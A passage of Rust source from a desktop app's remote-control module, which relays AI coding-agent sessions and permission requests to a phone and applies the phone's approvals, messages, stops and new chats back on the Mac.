//! coool Remote in the app (docs/REMOTE.md): Settings > Remote's commands, and the app's side of the engine
//! (crates/remote's `Host`): what the phone may see, and the app's own paths for answering a request, sending to a
//! chat, stopping it and starting one. The rules themselves are crates/remote's (`rules`); this file only maps
//! their narrow results onto the app: an answer is allow once / deny / a question's picks, or one of the request's
//! own remember options once the engine verified the phone's signature (never a mode change); a start is a known
//! folder in the mode `rules::start_mode` chose.
//!
//! Every remote action is shown where it happened: a line in the chat ("Allowed from Ada's iPhone"), and the
//! recent ones in Settings > Remote.
//!
//! Off by default. Its state lives in `~/Library/Application Support/coool/remote/` (a self-test's own folder
//! during a run), its private keys in the Keychain item `coool-remote-identity` (a file in the self-test's folder
//! during a run, so no test touches the Keychain).

pub(crate) mod shots;

use crate::{Core, Res, err};
use coool_core::chat::{ChatEvent, ChatEventKind, ChatState, PendingAnswer, RememberOption, RememberScope, ask_digest};
use coool_core::media::ToolPictures;
use coool_core::model::{Activity, ActivityKind};
use coool_core::tags;
use coool_remote::overview::{self, Step, StepKind};
use coool_remote::rules::{AlwaysRule, Answer, Cli, Delivery, Detail, Diff, Need, Project, QuestionInfo, Read, SessionInfo, Start, project_id};
use coool_remote::{ChatView, Remote, Status};
use serde::Deserialize;
use serde_json::{Value, json};
use std::collections::HashMap;
use std::sync::{Arc, Mutex, Weak};
use tauri::{AppHandle, Emitter, Manager, State};

/// The app ships with no relay: Remote appears only on a Mac whose `relay.json` (in Remote's state folder,
/// `~/Library/Application Support/coool/remote/`) names one. See docs/REMOTE.md, "Your own relay".
pub const DEFAULT_RELAY: &str = "";

/// What the refresher and the chat pump last saw, for the engine's thread to read without taking the Hub.
#[derive(Default)]
struct View {
    /// (session, its folder, its project root).
    sessions: Vec<(SessionInfo, String, String)>,
    /// Pending requests per chat, in arrival order.
    needs: HashMap<usize, Vec<Pending>>,
    /// Per CLI: (model, mode) a new chat starts with (Settings > General, from the page).
    defaults: HashMap<Cli, (Option<String>, Option<String>)>,
    /// Per CLI: the models a new chat can start on (Settings > General's list, from the page): (id, label).
    models: HashMap<Cli, Vec<(String, String)>>,
    /// Per session id: its timeline and Mission-control facts, for the overview (minor 1).
    timelines: HashMap<String, Timeline>,
    /// What the Needs-you page shows for each pending request (from the page): by [`note_key`].
    notes: HashMap<String, Note>,
    /// Commit trails per project root, read at most once a minute: (when, the trail's rows, branch).
    trails: HashMap<String, (u64, Vec<Value>, Option<String>)>,    /// Settings' "Tell agents about coool" (the page's): a remote start sends the coool context unless it is off.
    context_off: bool,
    /// The refresher has read every session there was at launch.
    loaded: bool,
}

#[derive(Clone)]
struct Timeline {
    activity: Arc<Vec<Activity>>,
    root: String,
    /// Sub-agents: (label, step in progress, finished).
    agents: Vec<(String, Option<String>, bool)>,
}

/// The page's words for a request (components/needs, lib/risk.ts, the AI read), as `remote_set_need_notes` gives them.
#[derive(Clone, Debug, Default, Deserialize)]
pub struct Note {
    #[serde(default)]
    what: Option<String>,
    #[serde(default)]
    risk: Option<String>,
    #[serde(default)]
    read: Option<Read>,
}

#[derive(Clone)]
struct Pending {
    request_id: String,
    /// The event that announced it: which instance of the request, as a CLI may use an id again. Numbered where the
    /// request came in from the CLI, and checked there again when it is answered.
    seq: u64,
    kind: &'static str,
    tool: String,
    summary: String,
    command: Option<String>,
    explanation: Option<String>,
    questions: Vec<QuestionInfo>,
    diff: Option<Diff>,
    plan: Option<String>,
    details: Vec<Detail>,
    cut: bool,
    always: Vec<AlwaysRule>,
    /// What the backend holds for it: its [`ask_digest`] and the options as they came, for an always-allow answer.
    ask: String,
    options: Vec<RememberOption>,
}

/// The phone's name for one pending request: the chat, the CLI's id for it, and which instance of that id. The last part
/// is new each time coool starts too, as chats are numbered from the start again then: an answer to a request that is
/// gone names nothing, whatever took its id.
fn need_id(chat: usize, p: &Pending) -> String {
    static LAUNCH: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    let launch = LAUNCH.get_or_init(|| crate::device::mcp::random_token()[..16].to_string());
    format!("{}-{launch}", note_key(chat, p))
}

/// The page's name for it (lib/remoteNotes.ts).
fn note_key(chat: usize, p: &Pending) -> String {
    format!("{chat}:{}:{}", p.request_id, p.seq)
}

/// The request waiting now that `need` names, and its chat.
fn pending(need: &Need) -> Option<(usize, Pending)> {
    view(|v| v.needs.iter().find_map(|(c, ps)| ps.iter().find(|p| need_id(*c, p) == need.id).map(|p| (*c, p.clone()))))
}

/// The option an always-allow answer chose, whole: only if the request is still the one the answer was checked against.
/// The backend compares it and the request's digest again as it answers.
fn chosen(p: &Pending, need: &Need, r: &AlwaysRule) -> Option<RememberOption> {
    let same = !p.cut && (Some(&p.ask), &p.tool, &p.summary, &p.command, &p.always) == (need.input.as_ref(), &need.tool, &need.summary, &need.command, &need.always);
    p.options.iter().find(|o| same && always_of(std::slice::from_ref(o)).first() == Some(r)).cloned()
}

/// Minor 3: the approval page's own "don't ask again" options, in its words, without any that changes the mode.
fn always_of(remember: &[RememberOption]) -> Vec<AlwaysRule> {
    remember
        .iter()
        .filter_map(|o| {
            let scope = match o.scope {
                RememberScope::Chat => "chat",
                RememberScope::Project => "project",
                RememberScope::User => "user",
            };
            let r = AlwaysRule::offered(&o.id, &o.label, &o.detail, scope, o.file.as_deref(), &o.rules, o.mode.as_deref())?;
            // What the CLI is told, to the letter: signed with the rest.
            Some(AlwaysRule { update: Some(o.update.clone()).filter(|u| !u.is_empty()), ..r })
        })
        .collect()
}

static VIEW: Mutex<Option<View>> = Mutex::new(None);

fn view<T>(f: impl FnOnce(&mut View) -> T) -> T {
    let mut g = VIEW.lock().unwrap();
    f(g.get_or_insert_with(View::default))
}

fn base(p: &str) -> String {
    std::path::Path::new(p).file_name().map(|s| s.to_string_lossy().into_owned()).unwrap_or_else(|| p.to_string())
}

/// A provider as the phone's protocol names it; None for one it doesn't know (OpenCode, Antigravity).
fn remote_cli(p: coool_core::model::Provider) -> Option<Cli> {
    use coool_core::model::Provider;
    match p {
        Provider::Claude => Some(Cli::Claude),
        Provider::Codex => Some(Cli::Codex),
        Provider::OpenCode | Provider::Antigravity => None,
    }
}

/// From each refresh (`Core::collect`): the sessions as the phone sees them. A self-test passes only its own
/// sessions (the refresh already keeps to them; checked again here) plus invented ones.
pub(crate) fn on_sessions(core: &Core, rows: &[(String, coool_core::model::Session, Option<coool_core::insights::Insight>)], waiting: &[usize]) {
    use coool_core::model::Status as S;
    let mut timelines = HashMap::new();
    // A chat that moved between Claude and GPT is listed once (moved.rs).
    let behind = crate::moved::left_behind();
    let mut out: Vec<(SessionInfo, String, String)> = rows
        .iter()
        .filter(|(_, s, _)| core.selftest.as_ref().is_none_or(|t| t.owns(&s.cwd)))
        .filter(|(key, s, _)| s.parent.is_none() && !behind.contains(key))
        // The phone's protocol knows Claude Code and Codex only (`rules::Cli`): other providers' sessions aren't sent.
        .filter_map(|(key, s, i)| Some((key, s, i, remote_cli(s.provider)?)))
        .map(|(key, s, _, cli)| {
            let state = if s.chat.is_some_and(|c| waiting.contains(&c)) || s.waiting_for.is_some() {
                "waiting"
            } else {
                match s.status {
                    S::Busy => "working",
                    S::Idle => "idle",
                    S::Ended => "ended",
                }
            };
            let updated = s.updated.duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as u64).unwrap_or(0);
            let title: String = tags::title(s.name.as_ref().map_or(&s.title, |n| &n.title)).chars().take(120).collect();
            let mut info = SessionInfo::new(key, &title, &base(&s.project), cli, state, &s.model, updated, s.chat.is_some());
            // Minor 1: what it does right now, and the turn so far.
            if s.status == S::Busy {
                let now = crate::remote::now_ms();
                let turn = s.activity.iter().rposition(|a| a.kind == ActivityKind::Prompt);
                info.step = s.current.as_ref().map(|c| c.chars().take(160).collect());
                info.agents = s.agents.iter().filter(|a| !a.finished).count() as u32;
                info.steps = s.activity.iter().skip(turn.map(|i| i + 1).unwrap_or(0)).filter(|a| a.kind == ActivityKind::Tool).count() as u32;
                info.turn_started = turn.and_then(|i| hms_ms(&s.activity[i].ts, now));
            }
            timelines.insert(key.clone(), Timeline { activity: s.activity.clone(), root: s.project.clone(), agents: s.agents.iter().map(|a| (if a.description.is_empty() { a.kind.clone() } else { a.description.clone() }, a.current.clone(), a.finished)).collect() });
            (info, s.cwd.clone(), s.project.clone())
        })
        .collect();
    if core.selftest.is_some() {
        // Invented sessions, so a test's snapshot has more than its one real chat (and nothing of the person's).
        for (i, (title, cli, state)) in [("Invented: tidy the parser tests", Cli::Codex, "idle"), ("Invented: sketch the settings page", Cli::Claude, "ended")].into_iter().enumerate() {
            out.push((SessionInfo::new(&format!("selftest:invented-{i}"), title, "invented-project", cli, state, "", 1_700_000_000_000 + i as u64, false), String::new(), String::new()));
        }
    }
    view(|v| {
        v.sessions = out;
        v.timelines = timelines;
    });
}

pub(crate) fn now_ms() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as u64).unwrap_or(0)
}

/// A timeline's `HH:MM:SS` (local time) as epoch ms: today, or yesterday when that would be in the future.
fn hms_ms(ts: &str, now: u64) -> Option<u64> {
    let mut it = ts.split(':').map(|x| x.parse::<u64>().ok());
    let (Some(Some(h)), Some(Some(m)), Some(Some(sec))) = (it.next(), it.next(), it.next()) else { return None };
    let secs = (now / 1000) as libc::time_t;
    // SAFETY: localtime_r writes into the struct we own.
    let mut tm: libc::tm = unsafe { std::mem::zeroed() };
    unsafe { libc::localtime_r(&secs, &mut tm) };
    let since_midnight = tm.tm_hour as u64 * 3600 + tm.tm_min as u64 * 60 + tm.tm_sec as u64;
    let midnight = now / 1000 - since_midnight;
    let mut t = (midnight + h * 3600 + m * 60 + sec) * 1000;
    if t > now + 60_000 {
        t = t.saturating_sub(86_400_000);
    }
    Some(t)
}

/// An Edit, MultiEdit or Write call's change, from its input (relative to `cwd` when inside it).
fn diff_of(tool: &str, input: &Value, cwd: &str) -> Option<Diff> {
    let path = input.get("file_path").or_else(|| input.get("path")).and_then(Value::as_str)?;
    let rel = if cwd.is_empty() { None } else { path.strip_prefix(cwd).and_then(|r| r.strip_prefix('/')) }.unwrap_or(path);
    let s = |k: &str| input.get(k).and_then(Value::as_str).unwrap_or("");
    match tool {
        "Edit" | "str_replace_based_edit_tool" => Some(Diff::new(rel, s("old_string"), s("new_string"))),
        "Write" => Some(Diff::new(rel, "", s("content"))),
        "MultiEdit" => {
            let edits = input.get("edits")?.as_array()?;
            let side = |k: &str| edits.iter().map(|e| e.get(k).and_then(Value::as_str).unwrap_or("")).collect::<Vec<_>>().join("\n⋯\n");
            Some(Diff::new(rel, &side("old_string"), &side("new_string")))
        }
        _ => None,
    }
}

/// Characters of a command, and of the fields the phone gets as `details` (all together).
const MAX_COMMAND: usize = 2_000;

/// `s` for the phone, and whether it was cut. The words at the end are for every phone, also one that doesn't know
/// [`Need::cut`]: what it allows is more than it shows.
fn cut_at(s: &str, max: usize) -> (String, bool) {
    let n = s.chars().count();
    if n <= max {
        return (s.to_string(), false);
    }
    (format!("{}\n… (cut: {} more characters, only on the Mac)", s.chars().take(max).collect::<String>(), n - max), true)
}

/// What the phone shows of a permission request.
#[derive(Debug, PartialEq)]
struct Asked {
    summary: String,
    command: Option<String>,
    explanation: Option<String>,
    diff: Option<Diff>,
    plan: Option<String>,
    details: Vec<Detail>,
    /// Not all of the request is in the above.
    cut: bool,
}

/// Every field of the input goes somewhere the phone shows it, or `cut` says it doesn't.
fn asked(tool: &str, summary: &str, input: &Value) -> Asked {
    let mut cut = false;
    let mut clip = |s: &str, max: usize| {
        let (s, c) = cut_at(s, max);
        cut |= c;
        s
    };
    let text = |k: &str| input.get(k).and_then(Value::as_str);
    let mut placed: Vec<&str> = Vec::new();
    let summary = clip(summary, 500);
    let command = ["command", "file_path", "url"].into_iter().find_map(|k| Some((k, text(k)?))).map(|(k, s)| {
        placed.push(k);
        clip(s, MAX_COMMAND)
    });
    let explanation = text("description").map(|s| {
        placed.push("description");
        clip(s, MAX_COMMAND)
    });
    let plan = text("plan").filter(|_| tool == "ExitPlanMode").map(|s| {
        placed.push("plan");
        clip(s, coool_remote::rules::MAX_PLAN)
    });
    // The whole path: a request says which file, not where in some folder.
    let diff = diff_of(tool, input, "");
    match tool {
        "Edit" | "str_replace_based_edit_tool" if diff.is_some() => placed.extend(["old_string", "new_string"].into_iter().filter(|k| text(k).is_some())),
        "Write" if diff.is_some() => placed.extend(text("content").map(|_| "content")),
        // Only edits that are nothing but the two texts.
        "MultiEdit" if input["edits"].as_array().is_some_and(|e| e.iter().all(|e| e.as_object().is_some_and(|o| o.len() == 2 && ["old_string", "new_string"].iter().all(|k| o.get(*k).is_some_and(Value::is_string))))) => placed.push("edits"),
        _ => {}
    }
    let mut details = Vec::new();
    let mut left = MAX_COMMAND;
    let mut add = |name: &str, v: &Value| {
        let s = v.as_str().map_or_else(|| v.to_string(), str::to_string);
        if details.len() == 24 || left == 0 && !s.is_empty() {
            clip("..", 0);
            return;
        }
        details.push(Detail { name: clip(name, 80), value: clip(&s, left) });
        left -= s.chars().count().min(left);
    };
    match input.as_object() {
        Some(o) => {
            for (k, v) in o.iter().filter(|(k, v)| !placed.contains(&k.as_str()) && !v.is_null()) {
                match v.as_object().filter(|_| k == "coool_device") {
                    // coool's own request about a device: its parts.
                    Some(o) => o.iter().filter(|(_, v)| !v.is_null()).for_each(|(k, v)| add(k, v)),
                    None => add(k, v),
                }
            }
        }
        None if input.is_null() => {}
        None => add("input", input),
    }
    // A path that hangs on a folder the phone isn't told doesn't say which file.
    cut |= diff.as_ref().is_some_and(|d| d.cut || !d.path.starts_with('/'));
    Asked { summary, command, explanation, diff, plan, details, cut }
}

/// From the chat pump, for every event: keeps each chat's pending requests.
pub(crate) fn on_chat_event(chat: usize, ev: &ChatEvent) -> bool {
    let seq = ev.seq;
    // A CLI may use an id again: the newer request is the one waiting under it.
    fn put(v: &mut View, chat: usize, p: Pending) {
        let ps = v.needs.entry(chat).or_default();
        ps.retain(|x| x.request_id != p.request_id);
        ps.push(p);
    }
    view(|v| match &ev.kind {
        ChatEventKind::PermissionRequest { request_id, tool, summary, input, remember } => {
            let kind = if tool == "ExitPlanMode" { "plan" } else { "permission" };
            let Asked { summary, command, explanation, diff, plan, details, cut } = asked(tool, summary, input);
            // A lasting permission only for what the phone can show whole.
            let always = if kind == "plan" || cut { vec![] } else { always_of(remember) };
            put(v, chat, Pending { request_id: request_id.clone(), seq, kind, tool: tool.clone(), summary, command, explanation, questions: vec![], diff, plan, details, cut, always, ask: ask_digest(tool, input), options: remember.clone() });
            true
        }
        ChatEventKind::Question { request_id, questions } => {
            let qs = questions.iter().map(|q| QuestionInfo { question: q.question.clone(), options: q.options.iter().map(|o| o.label.clone()).collect(), multi: q.multi_select, allow_other: q.allow_other && !q.secret }).collect();
            let summary = questions.first().map(|q| q.question.clone()).unwrap_or_default();
            put(v, chat, Pending { request_id: request_id.clone(), seq, kind: "question", tool: "Question".into(), summary, command: None, explanation: None, questions: qs, diff: None, plan: None, details: vec![], cut: false, always: vec![], ask: String::new(), options: vec![] });
            true
        }
        ChatEventKind::State { state } if *state != ChatState::WaitingPermission => v.needs.remove(&chat).is_some(),
        ChatEventKind::Exited { .. } | ChatEventKind::TurnEnd { .. } => v.needs.remove(&chat).is_some(),
        _ => false,
    })
}

#[derive(Deserialize)]
pub struct Defaults {
    claude: ModelMode,
    codex: ModelMode,
    /// The models a new chat can start on, per CLI (Settings > General's list): what a phone may choose from.
    #[serde(default)]
    models: Option<HashMap<String, Vec<ModelChoice>>>,
    /// Settings' "Tell agents about coool" (APP_SPEC "coool context"); absent: on.
    #[serde(default)]
    context: Option<bool>,
}

#[derive(Deserialize)]
struct ModelChoice {
    id: String,
    #[serde(default)]
    label: String,
}

#[derive(Deserialize)]
struct ModelMode {
    model: Option<String>,
    mode: Option<String>,
}

/// The app's side of the engine.
struct AppHost {
    app: AppHandle,
    core: Weak<Core>,
}

impl AppHost {
    fn core(&self) -> Result<Arc<Core>, String> {
        self.core.upgrade().ok_or_else(|| "coool is quitting".to_string())
    }

    /// The chat a session id names: a published key (`claude:<id>`) of a chat coool runs, or `chat:<n>`.
    fn chat_of(&self, core: &Core, session: &str) -> Option<usize> {
        if let Some(n) = session.strip_prefix("chat:").and_then(|n| n.parse().ok()) {
            return core.chats.lock().unwrap().contains_key(&n).then_some(n);
        }
        let known: Vec<usize> = core.chats.lock().unwrap().iter().filter(|(_, c)| c.key.as_deref() == Some(session)).map(|(id, _)| *id).collect();
        let sid = session.split_once(':').map(|(_, s)| s)?;
        // A conversation reopened shortly after its chat ended has two: the running one, else the newest.
        let chats = core.hub.lock().unwrap().chats();
        let of = |id: &usize| chats.iter().find(|c| c.id == *id).is_some_and(|c| c.running);
        known.iter().copied().max_by_key(|id| (of(id), *id)).or_else(|| chats.iter().filter(|c| c.session_id.as_deref() == Some(sid)).max_by_key(|c| (c.running, c.id)).map(|c| c.id))
    }

    fn note(&self, core: &Core, chat: usize, text: &str) {
        // A hosted chat's note is a host round trip: not with `chats` held (the refresher takes it under the hub).
        let h = core.chats.lock().unwrap().get(&chat).map(|c| c.handle.clone());
        if let Some(h) = h {
            h.note(text);
        }
        core.pump_waker.kick();
    }
}

impl coool_remote::Host for AppHost {
    fn sessions(&self) -> Vec<SessionInfo> {
        view(|v| v.sessions.iter().map(|(s, _, _)| s.clone()).collect())
    }

    fn needs(&self) -> Vec<Need> {
        let Ok(core) = self.core() else { return vec![] };
        let keys: HashMap<usize, Option<String>> = core.chats.lock().unwrap().iter().map(|(id, c)| (*id, c.key.clone())).collect();
        view(|v| {
            let mut out = Vec::new();
            for (chat, ps) in &v.needs {
                let session = keys.get(chat).cloned().flatten().unwrap_or_else(|| format!("chat:{chat}"));
                for p in ps {
                    let id = need_id(*chat, p);
                    let note = v.notes.get(&note_key(*chat, p)).cloned().unwrap_or_default();
                    out.push(Need {
                        command: p.command.clone(),
                        questions: p.questions.clone(),
                        explanation: p.explanation.clone(),
                        risk: note.risk,
                        what: note.what,
                        read: note.read,
                        diff: p.diff.clone(),
                        plan: p.plan.clone(),
                        details: p.details.clone(),
                        cut: p.cut,
                        input: Some(p.ask.clone()).filter(|a| !a.is_empty()),
                        always: p.always.clone(),
                        ..Need::new(&id, &session, p.kind, &p.tool, &p.summary)
                    });
                }
            }
            out
        })
    }

    fn projects(&self) -> Vec<Project> {
        let Ok(core) = self.core() else { return vec![] };
        let mut roots: Vec<String> = view(|v| v.sessions.iter().map(|(_, _, root)| root.clone()).filter(|r| !r.is_empty()).collect());
        roots.extend(core.hub.lock().unwrap().chats().into_iter().map(|c| coool_core::project::project_root(&c.cwd)));
        roots.retain(|r| std::path::Path::new(r).is_dir() && core.selftest.as_ref().is_none_or(|t| t.owns(r)));
        roots.sort();
        roots.dedup();
        roots.into_iter().map(|p| Project { id: project_id(&p), name: base(&p), path: p }).collect()
    }

    fn default_mode(&self, cli: Cli) -> Option<String> {
        view(|v| v.defaults.get(&cli).and_then(|d| d.1.clone()))
    }

    fn chat_tail(&self, session: &str, n: usize) -> Result<Value, String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be read from the phone")?;
        let handle = core.chats.lock().unwrap().get(&chat).map(|c| c.handle.clone()).ok_or("no such chat")?;
        let (events, _) = handle.events_since(0);
        let mut items: Vec<Value> = events
            .iter()
            .filter_map(|e| match &e.kind {
                ChatEventKind::UserMessage { text, .. } if tags::by_coool(text).is_some() => tags::by_coool(text).map(|t| json!({"role": "notice", "text": t})),
                // Attachments go to the phone by name only (the protocol has no field for them).
                ChatEventKind::UserMessage { text, attachments, .. } => {
                    let names: Vec<&str> = attachments.iter().map(|a| a.name.as_str()).collect();
                    let text = tags::message(text);
                    let text = if names.is_empty() { text.to_string() } else { format!("{}{}[Attached: {}]", text, if text.is_empty() { "" } else { "\n" }, names.join(", ")) };
                    Some(json!({"role": "user", "text": text}))
                }
                ChatEventKind::AssistantMessage { text, parent_tool_id: None, .. } if !text.is_empty() => Some(json!({"role": "assistant", "text": text})),
                ChatEventKind::ToolStart { name, summary, parent_tool_id: None, .. } => Some(json!({"role": "tool", "tool": name, "text": summary})),
                ChatEventKind::Notice { text, .. } => Some(json!({"role": "notice", "text": text})),
                _ => None,
            })
            .collect();
        let skip = items.len().saturating_sub(n);
        items.drain(..skip);
        for it in items.iter_mut() {
            if let Some(t) = it["text"].as_str().filter(|t| t.len() > 4000) {
                it["text"] = json!(t.chars().take(4000).collect::<String>());
            }
        }
        Ok(json!(items))
    }

    fn answer(&self, need: &Need, answer: &Answer, by: &str) -> Result<(), String> {
        let core = self.core()?;
        const CHANGED: &str = "the request changed since it was shown";
        let (chat, p) = pending(need).ok_or(CHANGED)?;
        // Allow once, deny, or the picks: no remember option is passed. A rule comes only from `check_always` (the
        // device's signature, over a rule of this request's own list), and is that option here. Whatever the answer, the
        // chat takes it only for this instance of the request, checked where it goes to the CLI.
        let a = match answer {
            Answer::AllowOnce => PendingAnswer::Allow,
            // The Mac's "Keep planning": the plan isn't approved; the note goes in as the next step's note.
            Answer::Deny | Answer::KeepPlanning(_) => PendingAnswer::Deny,
            Answer::Always(r) => PendingAnswer::Remember { ask: p.ask.clone(), option: chosen(&p, need, r).ok_or(CHANGED)? },
            Answer::Picks(p) => PendingAnswer::Answers(p.clone()),
        };
        core.with_chat(chat, |c| c.answer_pending(&p.request_id, p.seq, &a))?;
        if let Answer::KeepPlanning(Some(n)) = answer {
            core.with_chat(chat, |c| c.steer_with(n, false, &[]).map(|_| ()))?;
        }
        view(|v| {
            if let Some(ps) = v.needs.get_mut(&chat) {
                ps.retain(|x| x.seq != p.seq);
            }
        });
        let words = match answer {
            Answer::AllowOnce => format!("Allowed {} from {by}", need.tool),
            Answer::Always(r) => format!("{} · chosen from {by} with Face ID or Touch ID", r.label),
            Answer::Deny => format!("Denied {} from {by}", need.tool),
            Answer::Picks(_) => format!("Answered from {by}"),
            Answer::KeepPlanning(_) => format!("Asked to keep planning from {by}"),
        };
        self.note(&core, chat, &words);
        Ok(())
    }

    fn send(&self, session: &str, text: &str, how: Delivery, atts: &[Value], by: &str) -> Result<Option<String>, String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be reached from the phone")?;
        let atts = attachments(atts)?;
        // The agent is told the person writes from the phone (agent_context says what that means).
        let text = &tags::from_phone(text);
        // As the Mac's composer: a message, or a steering note (next step, or interrupting the one in progress).
        let note = match how {
            Delivery::Send => core.with_chat(chat, |c| c.send_with(text, &atts)).map(|_| None)?,
            Delivery::Next => core.with_chat(chat, |c| c.steer_with(text, false, &atts)).map(Some)?,
            Delivery::Interrupt => core.with_chat(chat, |c| c.steer_with(text, true, &atts)).map(Some)?,
        };
        let what = match how {
            Delivery::Send => "Sent",
            Delivery::Next => "Note for the next step sent",
            Delivery::Interrupt => "Interrupted and sent",
        };
        self.note(&core, chat, &format!("{what} from {by}"));
        Ok(note)
    }

    fn note(&self, session: &str, n: &coool_remote::rules::NoteAction, by: &str) -> Result<(), String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be reached from the phone")?;
        // Only a note this chat holds, still queued (the Mac's strip shows the same list).
        let handle = core.chats.lock().unwrap().get(&chat).map(|c| c.handle.clone()).ok_or("no such chat")?;
        let (events, _) = handle.events_since(0);
        let (text, atts) = queued_notes(&events).into_iter().find(|(id, ..)| *id == n.note).map(|(_, t, a)| (t, a)).ok_or("that note isn't queued in this chat any more")?;
        // As the Mac's strip: remove; or Now = withdraw it and send it again, interrupting the step.
        core.with_chat(chat, |c| c.cancel_steer(&n.note))?;
        if n.now {
            core.with_chat(chat, |c| c.steer_with(&text, true, &atts).map(|_| ()))?;
        }
        self.note(&core, chat, &format!("{} from {by}", if n.now { "Queued note delivered now" } else { "Queued note removed" }));
        Ok(())
    }

    fn chat_models(&self, session: &str) -> Vec<String> {
        let Ok(core) = self.core() else { return vec![] };
        let Some(chat) = self.chat_of(&core, session) else { return vec![] };
        chat_models_of(&core, chat).into_iter().map(|(id, _)| id).collect()
    }

    fn set_model(&self, session: &str, model: &str, by: &str) -> Result<(), String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be reached from the phone")?;
        // The Mac's model menu does exactly this (chat_set_model): the CLI switches; Codex from the next turn.
        core.with_chat(chat, |c| c.set_model(model))?;
        self.note(&core, chat, &format!("Model set to {model} from {by}"));
        Ok(())
    }

    fn transcribe(&self, job: coool_remote::Transcribe) -> Result<(), String> {
        voice_job(&self.app, job)
    }

    fn outbox(&self) -> Vec<(String, String, Value)> {
        std::mem::take(&mut *OUTBOX.lock().unwrap())
    }

    fn stop(&self, session: &str, by: &str) -> Result<(), String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be reached from the phone")?;
        // The app's Stop: the turn ends, the chat stays open.
        core.notifier.user_stopped(chat);
        core.with_chat(chat, |c| c.interrupt())?;
        self.note(&core, chat, &format!("Stopped from {by}"));
        Ok(())
    }

    fn start(&self, s: &Start, atts: &[Value], by: &str) -> Result<String, String> {
        let core = self.core()?;
        let provider = match s.cli {
            Cli::Claude => coool_core::model::Provider::Claude,
            Cli::Codex => coool_core::model::Provider::Codex,
        };
        let atts = attachments(atts)?;
        // The model the phone chose (one of `models`, checked by the rules), else the app's default for new chats.
        let model = s.model.clone().or_else(|| view(|v| v.defaults.get(&s.cli).and_then(|d| d.0.clone())));
        // The mode is the one the rules chose (never Bypass or full access); Ladder stays off; the coool context as
        // Settings say (the app fills in what the chat has).
        let context = (!view(|v| v.context_off)).then(coool_core::agent_context::AgentContext::default);
        let opts = coool_core::chat::ChatOptions { provider, cwd: s.project.path.clone(), resume: None, model, permission_mode: Some(s.mode.to_string()), ladder: None, context, account: None, fork: None, safe_commands: None, effort: None, ultracode: None };
        let id = crate::start_chat_with(&self.app, &core, opts)?;
        self.note(&core, id, &format!("Started from {by}"));
        core.with_chat(id, |c| c.send_with(&tags::from_phone(&s.text), &atts))?;
        Ok(format!("chat:{id}"))
    }

    fn models(&self, cli: Cli) -> Vec<String> {
        view(|v| v.models.get(&cli).map(|m| m.iter().map(|(id, _)| id.clone()).collect()).unwrap_or_default())
    }

    fn options(&self) -> Value {
        let mode_words = |id: &'static str| -> &'static str { match id {
            "default" => "Ask me before each change",
            "acceptEdits" => "Edit files freely, ask before commands",
            "plan" => "Plan first, change nothing until I say",
            "untrusted" => "Ask me before anything that isn’t plainly safe",
            "on-request" => "Work on its own, ask when it needs to",
            _ => id,
        } };
        view(|v| {
            let one = |cli: Cli| {
                let (model, mode) = v.defaults.get(&cli).cloned().unwrap_or_default();
                json!({
                    "models": v.models.get(&cli).map(|m| m.iter().map(|(id, label)| json!({"id": id, "label": label})).collect::<Vec<_>>()).unwrap_or_default(),
                    "modes": coool_remote::rules::start_modes(cli).iter().map(|m| json!({"id": m, "label": mode_words(m)})).collect::<Vec<_>>(),
                    "model": model,
                    "mode": coool_remote::rules::start_mode(cli, mode.as_deref()),
                })
            };
            json!({"claude": one(Cli::Claude), "codex": one(Cli::Codex)})
        })
    }

    fn overview(&self) -> Value {
        let Ok(core) = self.core() else { return Value::Null };
        overview_of(&core)
    }

    fn chat_view(&self, session: &str, since: Option<u64>, pictures: bool) -> Result<ChatView, String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be shown on the phone")?;
        // One lock at a time (never `chats` and `hub` together: the app takes them in its own order).
        let handle = core.chats.lock().unwrap().get(&chat).map(|c| c.handle.clone()).ok_or("no such chat")?;
        let cwd = core.hub.lock().unwrap().chats().into_iter().find(|x| x.id == chat).map(|x| x.cwd).unwrap_or_default();
        let (events, _) = handle.events_since(0);
        let devices = self.app.state::<Arc<crate::device::Devices>>();
        let mut v = build_view(&events, &cwd, since, pictures, &|p| devices.mcp.made(chat, p));
        v.meta = meta_of(&core, chat, &events);
        let mut panels = Vec::new();
        if crate::device::web::remote_has_page(&devices, chat) {
            panels.push("browser");
        }
        if devices.bound(chat).is_some() {
            panels.push("simulator");
        }
        v.live["devices"] = json!(panels);
        Ok(v)
    }

    fn chat_image(&self, session: &str, key: &str) -> Result<Vec<u8>, String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be shown on the phone")?;
        // Only a key this chat holds: an attachment it was sent, found in coool's own store, or a picture its agent
        // showed (`shots`). Never a path.
        if !coool_core::attach::valid_key(key) {
            return Err("no such image".into());
        }
        let handle = core.chats.lock().unwrap().get(&chat).map(|c| c.handle.clone()).ok_or("no such chat")?;
        let (events, _) = handle.events_since(0);
        let has = events.iter().any(|e| match &e.kind {
            ChatEventKind::UserMessage { attachments, .. } | ChatEventKind::Steer { attachments, .. } => attachments.iter().any(|a| a.key.as_deref() == Some(key)),
            _ => false,
        });
        if !has {
            let devices = self.app.state::<Arc<crate::device::Devices>>();
            return shots::image(key, &shots::pictures(&events, &|p| devices.mcp.made(chat, p))).unwrap_or_else(|| Err("no such image".into()));
        }
        let dir = coool_core::attach::store_dir().ok_or("no attachment store")?;
        let (path, _) = coool_core::attach::stored(&dir, key).ok_or("that image is no longer stored")?;
        phone_jpeg(&path, 1024, 600_000, std::time::Instant::now() + DECODE)
    }

    fn device_frame(&self, session: &str, device: &str) -> Result<Option<Vec<u8>>, String> {
        let core = self.core()?;
        let chat = self.chat_of(&core, session).ok_or("only chats coool runs can be shown on the phone")?;
        frame_for(&self.app, chat, device)
    }

    fn store_image(&self, img: &coool_remote::live::Image) -> Result<Value, String> {
        if img.kind == coool_remote::live::Kind::File {
            // Minor 2: a PDF or text file, checked again by its bytes; stored as a pasted file is, under a name the
            // Mac chooses ("iPhone file.<ending>") in coool's own store; the agent gets its path.
